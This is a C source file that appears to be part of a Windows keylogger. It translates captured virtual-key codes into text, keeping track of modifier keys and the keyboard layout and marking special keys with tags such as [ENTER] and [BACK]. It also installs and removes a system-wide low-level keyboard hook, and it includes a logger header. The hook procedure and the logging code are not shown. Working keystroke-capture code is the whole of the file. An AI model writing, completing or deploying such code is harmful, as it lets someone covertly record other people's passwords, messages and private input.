#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <time.h>
#include "../includes/config.h"
#include "../includes/keyboard.h"
#include "../includes/logger.h"
#include "../includes/utils.h"

char* Keyboard_VKCodeToChar(DWORD vkCode) {
    static char buffer[32];
    BYTE keyboardState[256];
    WCHAR unicodeBuffer[5];
    HKL layout;
    
    memset(keyboardState, 0, 256);
    
    if (GetAsyncKeyState(VK_SHIFT) & 0x8000) {
        keyboardState[VK_SHIFT] = 0x80;
        keyboardState[VK_LSHIFT] = 0x80;
    }
    
    if (GetAsyncKeyState(VK_CONTROL) & 0x8000) {
        keyboardState[VK_CONTROL] = 0x80;
        keyboardState[VK_LCONTROL] = 0x80;
    }
    
    if (GetAsyncKeyState(VK_MENU) & 0x8000) {
        keyboardState[VK_MENU] = 0x80;
        keyboardState[VK_LMENU] = 0x80;
    }
    
    if (GetKeyState(VK_CAPITAL) & 0x0001) {
        keyboardState[VK_CAPITAL] = 0x01;
    }
    
    layout = GetKeyboardLayout(0);
    
    int result = ToUnicodeEx(vkCode, MapVirtualKey(vkCode, MAPVK_VK_TO_VSC), keyboardState, unicodeBuffer, 4, 0, layout);
    
    if (result == 1) {
        if (unicodeBuffer[0] < 128 && unicodeBuffer[0] >= 32) {
            buffer[0] = (char)unicodeBuffer[0];
            buffer[1] = '\0';
            return buffer;
        } else if (unicodeBuffer[0] >= 128) {
            int len = WideCharToMultiByte(CP_UTF8, 0, unicodeBuffer, 1, buffer, 31, NULL, NULL);
            if (len > 0) {
                buffer[len] = '\0';
                return buffer;
            }
        }
    } else if (result == 2) {
        int len = WideCharToMultiByte(CP_UTF8, 0, unicodeBuffer, 2, buffer, 31, NULL, NULL);
        if (len > 0) {
            buffer[len] = '\0';
            return buffer;
        }
    } else if (result == -1) {
        ToUnicodeEx(vkCode, MapVirtualKey(vkCode, MAPVK_VK_TO_VSC), keyboardState, unicodeBuffer, 4, 0, layout);
        return "";
    }
    
    switch(vkCode) {
        case VK_SPACE: return " ";
        case VK_RETURN: return "[ENTER]";
        case VK_BACK: return "[BACK]";
        case VK_TAB: return "[TAB]";
        case VK_ESCAPE: return "";
        
        case VK_LSHIFT:
        case VK_RSHIFT:
        case VK_SHIFT: return "";
        case VK_LCONTROL:
        case VK_RCONTROL:
        case VK_CONTROL: return "";
        case VK_LMENU:
        case VK_RMENU:
        case VK_MENU: return "";
        case VK_LWIN: return "";
        case VK_RWIN: return "";
        
        case VK_CAPITAL: return "";
        case VK_NUMLOCK: return "";
        case VK_SCROLL: return "";
        
        case VK_INSERT: return "[INS]";
        case VK_DELETE: return "";
        case VK_HOME: return "[HOME]";
        case VK_END: return "[END]";
        case VK_PRIOR: return "[PGUP]";
        case VK_NEXT: return "[PGDN]";
        case VK_LEFT: return "[←]";
        case VK_RIGHT: return "[→]";
        case VK_UP: return "[↑]";
        case VK_DOWN: return "[↓]";
        
        case VK_F1: return "[F1]";
        case VK_F2: return "[F2]";
        case VK_F3: return "[F3]";
        case VK_F4: return "[F4]";
        case VK_F5: return "[F5]";
        case VK_F6: return "[F6]";
        case VK_F7: return "[F7]";
        case VK_F8: return "[F8]";
        case VK_F9: return "[F9]";
        case VK_F10: return "[F10]";
        case VK_F11: return "[F11]";
        case VK_F12: return "[F12]";
        
        case VK_NUMPAD0: return "0";
        case VK_NUMPAD1: return "1";
        case VK_NUMPAD2: return "2";
        case VK_NUMPAD3: return "3";
        case VK_NUMPAD4: return "4";
        case VK_NUMPAD5: return "5";
        case VK_NUMPAD6: return "6";
        case VK_NUMPAD7: return "7";
        case VK_NUMPAD8: return "8";
        case VK_NUMPAD9: return "9";
        case VK_MULTIPLY: return "*";
        case VK_ADD: return "+";
        case VK_SEPARATOR: return ",";
        case VK_SUBTRACT: return "-";
        case VK_DECIMAL: return ".";
        case VK_DIVIDE: return "/";
        
        case VK_SNAPSHOT: return "[PRTSC]";
        case VK_PAUSE: return "[PAUSE]";
        case VK_APPS: return "[MENU]";
        case VK_SLEEP: return "[SLEEP]";

        case VK_VOLUME_MUTE: return "[MUTE]";
        case VK_VOLUME_DOWN: return "[VOL-]";
        case VK_VOLUME_UP: return "[VOL+]";
        case VK_MEDIA_NEXT_TRACK: return "[NEXT]";
        case VK_MEDIA_PREV_TRACK: return "[PREV]";
        case VK_MEDIA_STOP: return "[STOP]";
        case VK_MEDIA_PLAY_PAUSE: return "[PLAY]";
        
        default:
            return "";
    }
}

BOOL Keyboard_InstallHook(HINSTANCE hInstance) {
    g_hKeyHook = SetWindowsHookEx(WH_KEYBOARD_LL, Keyboard_HookProc, hInstance, 0);
    return (g_hKeyHook != NULL);
}

void Keyboard_UninstallHook(void) {
    if (g_hKeyHook) {
        UnhookWindowsHookEx(g_hKeyHook);
        g_hKeyHook = NULL;
    }
}